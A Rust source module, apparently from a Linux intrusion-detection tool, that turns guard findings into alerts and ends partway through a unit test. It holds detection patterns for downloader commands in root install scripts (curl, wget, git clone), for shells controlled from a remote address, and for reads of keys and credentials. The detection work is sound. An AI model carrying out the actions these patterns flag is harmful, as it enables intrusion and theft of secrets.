use super::data::midnight;
use crate::disks;
use crate::guard::secrets::Kind;
use crate::guard::{self, Cause, Finding};
use crate::verdict::{self, Looked, Verdict};
use std::collections::HashSet;
use std::fs;
use std::io;
use std::net::SocketAddr;
use std::path::{Path, PathBuf};
use std::time::SystemTime;

#[derive(Clone, Debug)]
pub struct Alert {
    pub ts: i64,
    pub name: String,
    pub who: String,
    pub reason: String,
    pub facts: Vec<(&'static str, String)>,
    pub serious: bool,
    pub cleared: bool,
    pub cause: Option<Cause>,
    pub looked: Option<(u64, Looked)>,
    pub held: Option<String>,
    keys: Vec<String>,
}

#[derive(Default)]
pub struct Alerts {
    pub all: Vec<Alert>,
    pub checks: Vec<(String, String)>,
    pub seen: i64,
    cleared: HashSet<String>,
    changed: Option<[Option<SystemTime>; 6]>,
}

const STATE: &str = "seen";

impl Alert {
    pub fn fact(&self, name: &str) -> Option<&str> {
        self.facts.iter().find(|f| f.0 == name).map(|f| &*f.1)
    }

    fn waits(&mut self, h: &guard::pause::Held) {
        (self.held, self.serious) = (Some(h.id.clone()), true);
        let itself = self.fact("Started by").and(self.fact("Program")).map(last);
        let who = itself.as_ref().unwrap_or(if self.who.is_empty() { &self.name } else { &self.who });
        self.reason = format!("{who} is paused, waits for you");
        self.facts.insert(0, ("Paused", format!("all {} of its processes. Press c to let it go on, or E to end it", h.all.len())));
    }

    pub fn key(&self) -> &str {
        &self.keys[0]
    }

    pub fn cause_text(&self) -> Option<String> {
        if let Some(c) = &self.cause {
            return Some(format!("{} {}, {}", c.name, c.pid, if c.runs() { "running" } else { "ended" }));
        }
        let missing = match self.key().split('\t').nth(1)? {
            "Programs" | "Connections" | "Open ports" | "Hidden processes" | "Piped scripts" => "not saved",
            "Startup" | "Installs" | "Packages" | "Projects" | "AI tools" | "Extensions" | "Kernel modules" | "Containers" => "not known",
            _ => return None,
        };
        Some(missing.into())
    }

    fn places(&self) -> Vec<PathBuf> {
        let full = |text: &str| match text.strip_prefix("~/") {
            Some(rest) => PathBuf::from(std::env::var_os("HOME").unwrap_or_default()).join(rest),
            None => PathBuf::from(text),
        };
        let folder = self.fact("Directory").map(full);
        let file = self.fact("File").map(full).map(|f| folder.as_ref().map_or(f.clone(), |d| d.join(f)));
        let installed = self.fact("Package").filter(|_| folder.is_none()).and_then(installed);
        let module = self.fact("Module").map(|m| Path::new("/sys/module").join(m.replace('-', "_")));
        let all = [file, self.fact("Program").map(full), folder, installed, module];
        all.into_iter().flatten().filter(|p| p.is_absolute()).collect()
    }

    pub fn place(&self) -> Option<Result<PathBuf, PathBuf>> {
        let places = self.places();
        let there = places.iter().find(|p| p.symlink_metadata().is_ok());
        there.map(|p| Ok(p.clone())).or(places.first().map(|p| Err(p.clone())))
    }
}

fn installed(package: &str) -> Option<PathBuf> {
    let same = |name: &str| name.rsplitn(3, '-').nth(2) == Some(package);
    let mut all = fs::read_dir("/var/lib/pacman/local").ok()?.flatten();
    let dir = all.find(|e| same(&e.file_name().to_string_lossy()))?.path();
    Some(dir.join("install")).filter(|f| f.exists()).or(Some(dir))
}

const STOPPED: [&str; 4] = ["restart needed", "not checked", "max_user_watches reached", "needs rasd-setup"];

impl Alerts {
    pub fn stopped(&self) -> impl Iterator<Item = &(String, String)> {
        self.checks.iter().filter(|c| STOPPED.iter().any(|s| c.1.contains(s)))
    }

    #[cfg(test)]
    pub fn changed_for_test(&mut self) {
        self.changed = None;
    }

    pub fn refresh(&mut self, dir: &Path, now: i64) {
        let time = |name| fs::metadata(dir.join("guard").join(name)).and_then(|m| m.modified()).ok();
        let changed = Some(["findings", "status", guard::CAUSES, STATE, verdict::FILE, guard::pause::HELD].map(time));
        if self.changed == changed {
            return;
        }
        self.changed = changed;
        self.checks = guard::status(dir).unwrap_or_default();
        (self.seen, self.cleared) = (now - 24 * 3600, HashSet::new());
        for line in fs::read_to_string(dir.join("guard").join(STATE)).unwrap_or_default().lines() {
            match line.split_once('\t') {
                Some(("seen", ts)) => self.seen = ts.parse().unwrap_or(self.seen),
                Some(("cleared", key)) => drop(self.cleared.insert(key.into())),
                _ => {}
            }
        }
        self.all.clear();
        let mut causes = guard::causes(dir);
        let mut looked = verdict::all(dir);
        let mut held = guard::pause::held(dir);
        for (n, f) in guard::numbered(dir).unwrap_or_default() {
            let cause = causes.remove(&line(&f));
            self.add(&f, cause);
            let decided = looked.remove(&(n, f.ts)).map(|l| (n, l));
            if let Some(a) = self.all.last_mut() {
                a.facts.push(("Number", n.to_string()));
                a.cleared |= decided.as_ref().is_some_and(|d| d.1.verdict == Some(Verdict::FalseAlarm));
                a.looked = decided;
                if let Some(at) = held.iter().position(|h| h.is_about(&f)) {
                    a.waits(&held.remove(at));
                }
            }
        }
        for h in held {
            let mut a = read(&Finding { ts: h.ts, check: h.check.clone(), text: h.text.clone() });
            a.waits(&h);
            self.all.push(a);
        }
        self.sort();
    }

    fn add(&mut self, f: &Finding, cause: Option<Cause>) {
        let mut alert = Alert { cause, ..read(f) };
        alert.cleared = self.cleared.contains(&alert.keys[0]);
        if f.check == disks::CHECK {
            let day = midnight(f.ts, 0);
            let same = |a: &Alert| a.name == alert.name && a.reason == alert.reason && a.ts >= day;
            if let Some(i) = self.all.iter().position(same) {
                let mut old = self.all.remove(i);
                old.keys.append(&mut alert.keys);
                alert.cleared &= old.cleared;
                alert.keys = old.keys;
                alert.facts.push(("Times", format!("{} that day", alert.keys.len())));
            }
        }
        self.all.push(alert);
    }

    fn sort(&mut self) {
        self.all.sort_by_key(|a| (a.held.is_none(), a.cleared, std::cmp::Reverse(a.ts)));
    }

    pub fn news(&self) -> (usize, bool) {
        let new = self.all.iter().filter(|a| self.is_new(a));
        new.fold((0, false), |(n, serious), a| (n + 1, serious || a.serious))
    }

    pub fn is_new(&self, a: &Alert) -> bool {
        !a.cleared && a.ts > self.seen
    }

    pub fn open(&self) -> usize {
        self.all.iter().filter(|a| !a.cleared).count()
    }

    pub fn see(&mut self, dir: &Path, now: i64) -> io::Result<()> {
        let newest = self.all.iter().map(|a| a.ts).max().unwrap_or(0).min(now - 1);
        if newest <= self.seen {
            return Ok(());
        }
        self.seen = newest;
        self.save(dir)
    }

    pub fn clear(&mut self, dir: &Path, i: usize) -> io::Result<()> {
        let Some(alert) = self.all.get_mut(i) else { return Ok(()) };
        alert.cleared = !alert.cleared && alert.held.is_none();
        self.sort();
        self.save(dir)
    }

    pub fn clear_these(&mut self, dir: &Path, these: &[usize]) -> io::Result<()> {
        for i in these {
            self.all[*i].cleared = self.all[*i].held.is_none();
        }
        self.sort();
        self.save(dir)
    }

    pub fn answer(&mut self, dir: &Path, i: usize, go_on: bool) -> io::Result<()> {
        let Some(id) = self.all.get(i).and_then(|a| a.held.as_deref()) else { return Ok(()) };
        let done = guard::pause::answer(dir, id, go_on);
        self.changed = None;
        done
    }

    fn save(&mut self, dir: &Path) -> io::Result<()> {
        let cleared = self.all.iter().filter(|a| a.cleared).flat_map(|a| &a.keys);
        let mut text = format!("seen\t{}\n", self.seen);
        cleared.for_each(|k| text += &format!("cleared\t{k}\n"));
        let path = dir.join("guard").join(STATE);
        fs::write(path.with_extension("new"), text)?;
        fs::rename(path.with_extension("new"), path)
    }
}

#[cfg(test)]
pub fn is_named(f: &Finding) -> bool {
    read(f).fact("Text").is_none()
}

fn line(f: &Finding) -> String {
    format!("{}\t{}\t{}", f.ts, f.check, f.text)
}

fn read(f: &Finding) -> Alert {
    let mut a = Alert {
        ts: f.ts,
        name: f.check.clone(),
        who: String::new(),
        reason: f.text.clone(),
        facts: Vec::new(),
        serious: false,
        cleared: false,
        cause: None,
        looked: None,
        held: None,
        keys: vec![line(f)],
    };
    if understand(f, &mut a).is_none() {
        a.facts = vec![("Text", f.text.clone())];
    }
    a
}

fn sign(text: &str) -> (&'static str, bool) {
    [
        ("runs what it downloads", "runs a download", true),
        ("runs code that it unpacks", "runs hidden code", true),
        ("spells words as numbers", "runs hidden code", true),
        ("names files with", "names key files", true),
        ("holds a long piece", "holds unreadable text", false),
        ("a server without a name", "uses a server without a name", false),
        ("hides its output", "hides its output", false),
        ("uses the network", "uses the network", false),
        ("an install script, which it didn't have before", "has a new install script", false),
    ]
    .into_iter()
    .find(|s| text.contains(s.0))
    .map_or(("has an unusual script", false), |s| (s.1, s.2))
}

fn understand(f: &Finding, a: &mut Alert) -> Option<()> {
    let (whole, origin) = guard::origin::apart(&f.text);
    let again = whole.strip_prefix("Something let a paused program go on without your answer, and it was paused again: ");
    let whole = again.unwrap_or(whole);
    let (text, by) = match f.check.as_str() {
        "Startup" | "Commands" => whole.split_once(", written by ").map_or((whole, None), |(t, by)| (t, Some(by))),
        _ => (whole, None),
    };
    a.facts.extend(by.map(|b| ("Written by", b.to_string())));
    let check = f.check.as_str();
    match check {
        "Lost files" | "Programs" | "Hidden processes" | "Kernel modules" | "Firmware" | "Containers" => about_programs(check, text, a)?,
        "Installs" | "Piped scripts" | "Packages" | "Projects" | "AI tools" | "Extensions" => about_supply(check, text, a)?,
        "Connections" | "Open ports" | "Bluetooth" | "Network" | "USB devices" | "Logins from outside" => about_ways(check, text, a)?,
        "Guard" => about_guard(text, a)?,
        _ => about_system(check, text, a)?,
    }
    let reason = ("Reason", a.reason.clone());
    a.facts.insert(0, reason);
    a.facts.extend(origin.map(|o| ("Origin", o.to_string())));
    a.facts.extend(again.map(|_| ("Paused", "again, after something let it go on without your answer".to_string())));
    Some(())
}

fn set(a: &mut Alert, who: String, reason: &str, serious: bool) {
    (a.reason, a.who, a.serious) = (format!("{who} {reason}"), who, serious);
}

fn last(path: &str) -> String {
    path.trim_end_matches('/').rsplit(['/', ':']).next().unwrap_or(path).to_string()
}

fn about_programs(check: &str, text: &str, a: &mut Alert) -> Option<()> {
    match check {
        "Lost files" => {
            let (at, reason, serious) = [(" overwrote ", "encrypts your files", true), (" deleted ", "deletes your files", true), (" changed ", "changes your files", false)]
                .into_iter()
                .find_map(|(verb, reason, serious)| Some((text.find(verb)?, reason, serious)))?;
            set(a, last(&text[..at]), reason, serious);
            a.facts.push(("Program", text[..at].into()));
            a.facts.push(("Detail", text[at + 1..].into()));
        }
        "Programs" if text.contains(" passed itself off as ") => {
            let (path, claimed) = text.split_once(" passed itself off as ")?;
            set(a, last(path), "goes by a borrowed name", true);
            a.facts.push(("Program", path.into()));
            a.facts.push(("Passed as", claimed.into()));
        }
        "Programs" if text.ends_with(" has the name of a program of the system, and isn't it") => {
            let path = text.strip_suffix(" has the name of a program of the system, and isn't it")?;
            set(a, last(path), "goes by a borrowed name", true);
            a.facts.push(("Program", path.into()));
        }
        "Programs" => {
            let (what, by) = match text.rsplit_once(", started by ") {
                Some((what, by)) => (what, Some(by)),
                None => (text, None),
            };
            let (path, reason, serious) = [
                (" was started from memory, without a file", "runs from memory", true),
                (" was started from a folder for temporary files", "runs from a temporary folder", false),
                (" was started from a hidden folder", "runs from a hidden folder", false),
                (" is a hidden file", "is a hidden file", false),
                (" deleted its own file as it started", "deleted itself", false),
            ]
            .into_iter()
            .find_map(|(end, reason, serious)| Some((what.strip_suffix(end)?, reason, serious)))?;
            set(a, last(path), reason, serious);
            a.facts.push(("Program", path.into()));
            a.facts.extend(by.map(|b| ("Started by", b.to_string())));
        }
        "Hidden processes" => {
            let (name, rest) = text.split_once(" is running as process ")?;
            set(a, name.into(), "is a hidden process", true);
            a.facts.push(("PID", rest.split(',').next()?.into()));
        }
        "Kernel modules" if text.contains(" was given to the kernel to load") => {
            let (name, rest) = text.split_once(" was given to the kernel to load, from ")?;
            set(a, name.into(), "is an unknown kernel module", true);
            a.facts.push(("Module", name.into()));
            a.facts.push(("File", rest.split_once(", which no package installed")?.0.into()));
        }
        "Kernel modules" => {
            let name = text.split_once(" is loaded")?.0;
            set(a, name.into(), "is an unknown kernel module", true);
            a.facts.push(("Module", name.into()));
        }
        "Firmware" => {
            let (what, change) = text.strip_prefix("This computer's ")?.split_once(" changed from ")?;
            set(a, what.into(), "changed", false);
            let (from, to) = change.split_once(" to ")?;
            a.facts.push(("Before", from.into()));
            a.facts.push(("Now", to.split(". ").next()?.into()));
        }
        "Containers" => {
            let (from, powers) = text.strip_prefix("A container")?.split_once(" can control this computer: ")?;
            let (project, image) = from.split_once("from ")?;
            set(a, image.rsplit('/').next()?.into(), "can control the computer", false);
            a.facts.push(("Image", image.into()));
            a.facts.extend(project.trim().strip_prefix("of ").map(|p| ("Compose", p.to_string())));
            a.facts.push(("Detail", powers.into()));
        }
        _ => return None,
    }
    Some(())
}

fn about_guard(text: &str, a: &mut Alert) -> Option<()> {
    if let Some((path, claimed)) = text.strip_suffix(", like a part of the kernel").and_then(|t| t.rsplit_once(" goes by the name ")) {
        set(a, last(path), "goes by a borrowed name", true);
        a.facts.push(("Program", path.into()));
        a.facts.push(("Passed as", claimed.into()));
    } else if let Some((path, _)) = text.split_once(" was replaced without Rasd being restarted") {
        set(a, last(path), "was replaced without a restart", false);
        a.facts.push(("Program", path.into()));
    } else if let Some(rest) = text.strip_prefix("Something is mounted over /proc/") {
        let pid = rest.split(',').next()?;
        set(a, format!("process {pid}"), "is hidden by a mount", true);
        a.facts.push(("PID", pid.into()));
    } else {
        let (_, name, reason, serious) = [
            ("The guard was ended without warning", "guard", "was ended without warning", true),
            ("The guard was switched off", "guard", "was switched off", true),
            ("Rasd's part in the kernel was switched off", "kernel part", "was switched off", true),
            ("The list of alerts was changed", "list of alerts", "was changed from outside", true),
            ("The guard stood still", "guard", "stood still", false),
            ("The guard fell behind", "guard", "missed something", false),
            ("More ", "guard", "missed something", false),
        ]
        .into_iter()
        .find(|s| text.starts_with(s.0))?;
        set(a, name.into(), reason, serious);
        a.facts.push(("Detail", text.into()));
    }
    Some(())
}

fn about_system(check: &str, text: &str, a: &mut Alert) -> Option<()> {
    match check {
        "Secrets" => {
            let advice = [". If you didn't expect that, stop it and change what it read", ". If that wasn't you searching your files, stop it"];
            let story = text.ends_with(advice[0]);
            let text = advice.iter().find_map(|end| text.strip_suffix(end)).unwrap_or(text);
            let bait = text.strip_suffix(", a fake key").and_then(|t| Some((t.rfind(" read ")?, "read a fake key".to_string())));
            let read = || Kind::ALL.iter().filter_map(|k| Some((text.rfind(&format!(" read {} (", k.what()))?, format!("read {}", k.what())))).max();
            let looked = || Some((text.split_once(" commands that inspect this computer (")?.0.rfind(" ran ")?, "inspects this computer".to_string()));
            let (at, reason) = bait.or_else(read).or_else(looked)?;
            let (who, did) = text.split_at(at);
            let loaded = who.strip_suffix(" was loaded,").and_then(|w| w.split_once(", into which "));
            let path = match loaded {
                Some((path, _)) => path,
                None if who.ends_with(',') => [", started by ", ", which "].iter().fold(who, |w, middle| w.rsplit_once(middle).map_or(w, |w| w.0)).trim_end_matches(','),
                None => who,
            };
            let started = who[path.len()..].strip_suffix(',').and_then(|w| w.rsplit_once(", started by ")).map(|s| s.1).filter(|_| !story);
            set(a, started.map(String::from).unwrap_or_else(|| last(loaded.map_or(path, |l| l.1))), &reason, true);
            a.facts.push(("Program", path.into()));
            a.facts.extend(started.map(|s| ("Started by", s.to_string())));
            a.facts.extend(loaded.map(|l| ("Loaded", l.1.to_string())));
            a.facts.push(("Detail", text[path.len()..].trim_start_matches([',', ' ']).into()));
            let to = did.rsplit_once(" talks to ").and_then(|t| t.1.split(' ').next()).filter(|to| to.parse::<SocketAddr>().is_ok());
            a.facts.extend(to.map(|to| ("Address", to.to_string())));
        }
        "Settings" => {
            let (file, value) = text.strip_suffix('`')?.split_once(" now sets `")?;
            set(a, last(file), "has a new setting", false);
            a.facts.push(("File", file.into()));
            a.facts.push(("Setting", value.into()));
        }
        "Commands" if text.contains(" is new, and has the name of the system's ") => {
            let path = text.split_once(" is new, and has the name of the system's ")?.0;
            set(a, last(path), "stands in for a system program", false);
            a.facts.push(("Program", path.into()));
        }
        "Startup" if text.contains(" was written to and holds what it held before") => {
            let (what, path) = text.strip_suffix(" was written to and holds what it held before")?.split_once(" /")?;
            set(a, last(path), "was changed and put back", true);
            a.facts.push(("File", format!("/{path}")));
            a.facts.push(("Kind", what.trim_start_matches("The ").into()));
        }
        "Startup" if text.contains(" came and went within a moment: ") => {
            let (what, path) = text.split_once(" came and went within a moment: ")?;
            set(a, last(path), "came and went", true);
            a.facts.push(("File", path.into()));
            a.facts.push(("Kind", what.trim_start_matches("A ").into()));
        }
        "Commands" if text.contains(" was changed") => {
            let (path, rest) = text.split_once(" was changed")?;
            set(a, last(path), if rest.starts_with(" and put back") { "was changed and put back" } else { "is a changed system program" }, true);
            a.facts.push(("Program", path.into()));
            a.facts.extend(rest.split_once("the package ").map(|r| ("Package", r.1.to_string())));
        }
        "Startup" => {
            let (what, place) = text.split_once(": ")?;
            let (path, starts) = match place.split_once(", which starts ") {
                Some((path, program)) => (path, Some(program)),
                None => (place, None),
            };
            let (verb, what) = what.split_once(' ')?;
            let key = what == "list of keys that can log in";
            let what = if key { "login key" } else { what.trim_end_matches(" of yours") };
            set(a, last(path), &format!("{} a {} {what}", if key { "has" } else { "is" }, verb.to_lowercase()), key);
            a.facts.push(("File", path.into()));
            a.facts.extend(starts.map(|p| ("Starts", p.to_string())));
        }
        "Weak spots" | "Root programs" => {
            let path = text.split([' ', ',']).find(|w| w.starts_with('/') && w.len() > 1);
            let reason = [
                (" can change /", "can be changed by others"),
                (" is in the group ", "is in a risky group"),
                ("has user ID 0", "is root by another name"),
                ("has no password", "has no password"),
                ("SSH ", "SSH server opened up"),
                ("other users can read ", "can be read by others"),
                (" can run in place of ", "stands in for a system program"),
                ("control Docker", "gets root's rights"),
                ("runs as root for", "runs as root for anyone"),
                ("runs with the rights of", "gives a group's rights"),
                ("a new account that can log in: ", "is a new account"),
                (" was added to the group ", "is a new administrator"),
                ("everyone can read ", "can be read by others"),
                (" was made to run with ", "gives extra rights"),
                (" may ", "gives extra rights"),
            ]
            .into_iter()
            .find(|r| text.contains(r.0))?;
            let who = ["account ", "a new account that can log in: "].iter().find_map(|s| text.strip_prefix(s)).unwrap_or(text);
            let name = path.map(last).or_else(|| who.split(' ').next().map(String::from))?;
            set(a, name, reason.1, true);
            a.facts.extend(path.map(|p| ("File", p.to_string())));
            a.facts.push(("Detail", text.into()));
        }
        "Tampering" => {
            if let Some(rest) = text.strip_prefix("Protection lowered: ") {
                let (_, setting) = rest.rsplit_once(" (")?;
                set(a, setting.split(' ').next()?.into(), "protects less than before", true);
                a.facts.push(("Detail", rest.into()));
            } else if text.starts_with("The firewall ") {
                set(a, "firewall".into(), "was switched off", true);
            } else if let Some(path) = text.strip_suffix(" has a second name, through which it can be changed unnoticed") {
                set(a, last(path), "has a second name", true);
                a.facts.push(("File", path.into()));
            } else {
                let path = text.strip_suffix(" was emptied or removed")?.split(' ').find(|w| w.starts_with('/'))?;
                set(a, last(path), "was emptied", false);
                a.facts.push(("File", path.into()));
            }
        }
        disks::CHECK => {
            let (name, rest) = text.split_once(" gave no answer for ")?;
            let (secs, trim) = match rest.split_once("; ") {
                Some((secs, _)) => (secs, true),
                None => (rest, false),
            };
            set(a, name.into(), "gave no answer", true);
            a.facts.push(("Duration", secs.into()));
            a.facts.extend(trim.then(|| ("Trim", "not scheduled".to_string())));
        }
        _ => return None,
    }
    Some(())
}

fn about_supply(check: &str, text: &str, a: &mut Alert) -> Option<()> {
    match check {
        "Installs" => {
            let (name, rest) = text.split_once(": ")?;
            let command = rest.split_once('`').and_then(|r| Some(r.1.rsplit_once('`')?.0));
            let root = rest.contains(" as root, runs `");
            let downloads = command.is_some_and(|c| {
                ["curl", "wget", "http:", "https:", "ftp:", "git clone", "aria2c"].iter().any(|d| c.contains(d))
            });
            let reason = [
                (" as root, runs `", if downloads { "runs an install script that downloads" } else { "runs an install script" }),
                ("can't tell which file", "has an install script that can't be found"),
                ("build script now runs", "has a changed build script"),
                ("now contains a ready-made program", "has a ready-made program"),
                ("build script now names", "uses a new server"),
                ("took over this package", "has a new maintainer"),
                ("maintainer changed", "has another maintainer"),
                ("gave up this package", "has no maintainer"),
                ("no longer has this package", "is gone from the AUR"),
                ("more findings", "has more findings"),
            ]
            .into_iter()
            .find(|r| rest.contains(r.0))?;
            set(a, name.into(), reason.1, root && downloads);
            a.facts.push(("Package", name.into()));
            match command {
                Some(c) => a.facts.push(("Command", c.into())),
                None => a.facts.push(("Detail", rest.into())),
            }
        }
        "Piped scripts" => {
            let (program, rest) = text.strip_prefix("stopped ")?.split_once(" before it ran the script from ")?;
            let (from, why) = rest.split_once(": ")?;
            set(a, last(from), "was stopped before it ran", true);
            a.facts.push(("Address", from.into()));
            a.facts.push(("Program", program.into()));
            a.facts.push(("Detail", why.into()));
        }
        "Packages" => {
            if let Some((path, code)) = text.split_once(" runs each time Python starts: ") {
                set(a, last(path), "runs with Python", false);
                a.facts.push(("File", path.into()));
                a.facts.push(("Command", code.into()));
            } else if let Some(path) = text.strip_suffix(" runs each time Python starts") {
                set(a, last(path), "runs with Python", false);
                a.facts.push(("File", path.into()));
            } else {
                let (first, rest) = text.split_once(": ")?;
                let (reason, serious) = sign(rest);
                let name = match rest.strip_prefix("the install script of ") {
                    Some(package) => {
                        a.facts.push(("Directory", first.into()));
                        package.split(' ').take(2).collect::<Vec<_>>().join(" ")
                    }
                    None => ["Rust crate ", "Ruby gem ", "Python package "].iter().find_map(|s| first.strip_prefix(s)).unwrap_or(first).into(),
                };
                a.facts.insert(0, ("Package", name.clone()));
                set(a, name, reason, serious);
                a.facts.push(("Detail", rest.into()));
            }
        }
        "Projects" => {
            let (project, rest) = text.split_once(": ")?;
            let (reason, serious) = match rest {
                r if r.starts_with("opening it in VS Code starts") => ("runs a command in VS Code", false),
                r if r.starts_with("git runs `") => ("runs a command with git", false),
                r => sign(r),
            };
            set(a, last(project), reason, serious);
            a.facts.push(("Directory", project.into()));
            let command = rest.split_once('`').and_then(|r| Some(r.1.rsplit_once('`')?.0));
            let hook = rest.strip_prefix("git hook ").and_then(|r| r.split(' ').next());
            let (file, trigger) = match rest {
                r if r.starts_with("opening it in VS Code") => (".vscode/tasks.json".into(), "opened in VS Code"),
                r if r.starts_with("git runs `") => (".git/config".into(), "any git command"),
                r if r.starts_with("git setting ") => (".git/config".into(), ""),
                _ => (hook.map_or(".envrc".into(), |h| format!(".git/hooks/{h}")), ""),
            };
            a.facts.push(("File", file));
            match command.filter(|_| !trigger.is_empty()) {
                Some(command) => a.facts.extend([("Command", command.into()), ("Trigger", trigger.into())]),
                None => a.facts.push(("Detail", rest.into())),
            }
        }
        "AI tools" => {
            if let Some((who, rest)) = text.split_once(" now starts `") {
                let (command, place) = rest.rsplit_once("`, ")?;
                let (project, tool) = who.split_once(": ").unwrap_or(("", who));
                set(a, tool.into(), "starts a new command", false);
                a.facts.extend((!project.is_empty()).then(|| ("Directory", project.to_string())));
                let file = place.trim_start_matches("set in ").trim_start_matches("added to ");
                a.facts.push(("File", file.trim_end_matches(" without a commit").into()));
                a.facts.push(("Command", command.into()));
                a.facts.extend(place.ends_with(" without a commit").then(|| ("Commit", "none".to_string())));
            } else {
                let (project, rest) = text.split_once(": ")?;
                let (script, why) = rest.split_once(", which a tool starts by itself, ")?;
                let (reason, serious) = sign(why);
                set(a, last(script), reason, serious);
                a.facts.push(("Directory", project.into()));
                a.facts.push(("File", script.into()));
                a.facts.push(("Detail", why.into()));
            }
        }
        "Extensions" => {
            if let Some((browser, name)) = text.split_once(" has a new extension that isn't from its store: ") {
                set(a, name.into(), "isn't from the store", false);
                a.facts.push(("Browser", browser.into()));
            } else {
                let (app, rest) = text.split_once(" extension ")?;
                let (name, what, reason, serious) = [
                    (" may now do more: ", "has new powers"),
                    (" now brings another one along: ", "brings another one"),
                    (" is new, and was installed", "isn't from the store"),
                ]
                .into_iter()
                .find_map(|(m, reason)| rest.split_once(m).map(|(name, what)| (name, what, reason, false)))
                .or_else(|| {
                    let (name, what) = rest.split_once(": ")?;
                    let (reason, serious) = sign(what);
                    Some((name, what, reason, serious))
                })?;
                set(a, name.into(), reason, serious);
                a.facts.push(("App", app.into()));
                a.facts.push(("Detail", what.trim_start().into()));
            }
        }
        _ => return None,
    }
    Some(())
}

fn about_ways(check: &str, text: &str, a: &mut Alert) -> Option<()> {
    match check {
        "Connections" if text.ends_with(": another computer may be in control of this one") => {
            let text = text.strip_suffix(": another computer may be in control of this one")?;
            let (shell, to, how) = text.match_indices(" takes its commands from ").find_map(|(at, words)| {
                let (to, how) = text[at + words.len()..].split_once(", ")?;
                to.parse::<SocketAddr>().is_ok().then_some((&text[..at], to, how))
            })?;
            let by = ["through ", "its input is that connection, started by "].iter().find_map(|s| how.strip_prefix(s))?;
            set(a, last(shell), "takes commands from outside", true);
            a.facts.push(("Program", shell.into()));
            a.facts.push(("Through", by.into()));
            a.facts.push(("Address", to.into()));
        }
        "Connections" if text.contains(", which has no business on the internet, ") => {
            let (path, rest) = text.split_once(", which has no business on the internet, ")?;
            set(a, last(path), "should never be online", true);
            a.facts.push(("Program", path.into()));
            a.facts.push(("Address", rest.rsplit_once(" to ")?.1.into()));
        }
        "Connections" if text.ends_with(", on an unusual port") => {
            let (script, rest) = text.strip_suffix(", on an unusual port")?.split_once(", which ")?;
            let (program, rest) = rest.split_once(" runs, ")?;
            set(a, last(script), "went online on an unusual port", true);
            a.facts.push(("Script", script.into()));
            a.facts.push(("Program", program.into()));
            a.facts.push(("Address", rest.rsplit_once(" to ")?.1.into()));
        }
        "Connections" => {
            let (path, rest) = text.split_once(", which no package installed, ")?;
            let odd = !rest.starts_with("connected");
            set(a, last(path), if odd { "went online from an odd place" } else { "went online for the first time" }, odd);
            a.facts.push(("Program", path.into()));
            a.facts.push(("Address", rest.rsplit_once(" to ")?.1.into()));
            a.facts.push(("Package", "none".into()));
        }
        "Open ports" => {
            if let Some((name, rest)) = text.split_once(" opened a tunnel from ") {
                let (from, to) = rest.split_once(" to ")?;
                set(a, name.into(), "opened a tunnel", false);
                a.facts.push(("From", from.into()));
                a.facts.push(("Target", to.into()));
            } else {
                let (name, rest) = text.split_once(" opened ")?;
                let (port, rest) = rest.split_once(" to the network")?;
                let (at, path) = match rest.split_once(": /") {
                    Some((at, path)) => (at, Some(format!("/{path}"))),
                    None => (rest, None),
                };
                set(a, name.into(), "opened a port", false);
                a.facts.push(("Port", port.replace(" port", "")));
                a.facts.extend(at.strip_prefix(" at ").map(|l| ("Listens", l.to_string())));
                a.facts.extend(path.map(|p| ("Program", p)));
            }
        }
        "Bluetooth" => match text.strip_prefix("New paired ") {
            Some(rest) => {
                let (what, rest) = rest.split_once(": ")?;
                let (name, mac) = rest.strip_suffix(')')?.rsplit_once(" (")?;
                set(a, name.into(), if what == "keyboard" { "is a new keyboard" } else { "is a new device" }, false);
                a.facts.push(("MAC", mac.into()));
            }
            None => set(a, "Bluetooth".into(), "shows this computer to others nearby", false),
        },
        "Logins from outside" => {
            let (user, rest) = text.strip_suffix(", for the first time from there")?.split_once(" logged in from ")?;
            let (from, service) = rest.rsplit_once(" with ")?;
            set(a, user.into(), "logged in from a new place", false);
            a.facts.push(("From", from.into()));
            a.facts.push(("Service", service.into()));
        }
        "Network" if text.ends_with(" addresses that nobody has") => {
            let (who, what) = text.rsplit_once(" searches the network for computers: ")?;
            set(a, who.into(), "searches the network", false);
            a.facts.push(("Detail", what.into()));
        }
        "Network" if text.ends_with(", as when another computer tries many ports of this one") => {
            set(a, "another computer".into(), "seems to scan ports", false);
            a.facts.push(("Detail", text.into()));
        }
        "Network" => {
            let (name, rest) = text.rsplit_once(": ")?;
            let (reason, serious) = [
                ("Wi-Fi with no", "has no encryption", false),
                ("Wi-Fi with WEP", "uses weak encryption (WEP)", false),
                ("new DNS server", "has a new DNS server", false),
                ("new gateway", "has a new gateway", false),
            ]
            .into_iter()
            .find_map(|r| rest.starts_with(r.0).then_some((r.1, r.2)))
            .or(rest.ends_with(" while connected").then_some(("has an address that moved", true)))?;
            set(a, name.into(), reason, serious);
            match rest.strip_prefix("new DNS server ") {
                Some(server) => a.facts.push(("Server", server.into())),
                None => a.facts.push(("Detail", rest.into())),
            }
        }
        "USB devices" => {
            let (what, rest) = text.strip_prefix("New device")?.split_once(": ")?;
            let (name, id) = rest.strip_suffix(')')?.rsplit_once(" (")?;
            let powers = what.strip_prefix(" as ").unwrap_or("");
            set(a, name.into(), if powers.contains("keyboard") { "is a new keyboard" } else { "is a new device" }, false);
            a.facts.push(("ID", id.into()));
            a.facts.extend((!powers.is_empty()).then(|| ("Acts as", powers.to_string())));
        }
        _ => return None,
    }
    Some(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn reads_what_the_guard_writes() {
        let of = |check: &str, text: &str| {
            let a = read(&Finding { ts: 5, check: check.into(), text: text.into() });
            assert_eq!(a.name, check, "{text}");
            (a.reason, a.serious)
        };
        for (check, text, reason, serious) in [
            ("Programs", "/tmp/a b/late was started from a folder for temporary files, started by zsh", "late runs from a temporary folder", false),
            ("Tampering", "The shell history /home/a/.zsh_history was emptied or removed", ".zsh_history was emptied", false),
            ("Tampering", "The firewall no longer keeps new connections out", "firewall was switched off", true),
            ("Tampering", "Protection lowered: x (kernel.kptr_restrict went from 2 to 0)", "kernel.kptr_restrict protects less than before", true),
            ("Lost files", "/home/a/x.py deleted 150 of your files within a minute in /home/a/b", "x.py deletes your files", true),
            ("Programs", "/home/a/x passed itself off as /usr/bin/ssh", "x goes by a borrowed name", true),
            ("Programs", "/memfd:x was started from memory, without a file", "x runs from memory", true),
            ("Startup", "New service of yours: /home/me/.config/systemd/user/a.service, which starts /x", "a.service is a new service", false),
            ("Startup", "Changed list of keys that can log in: /home/me/.ssh/authorized_keys", "authorized_keys has a changed login key", true),
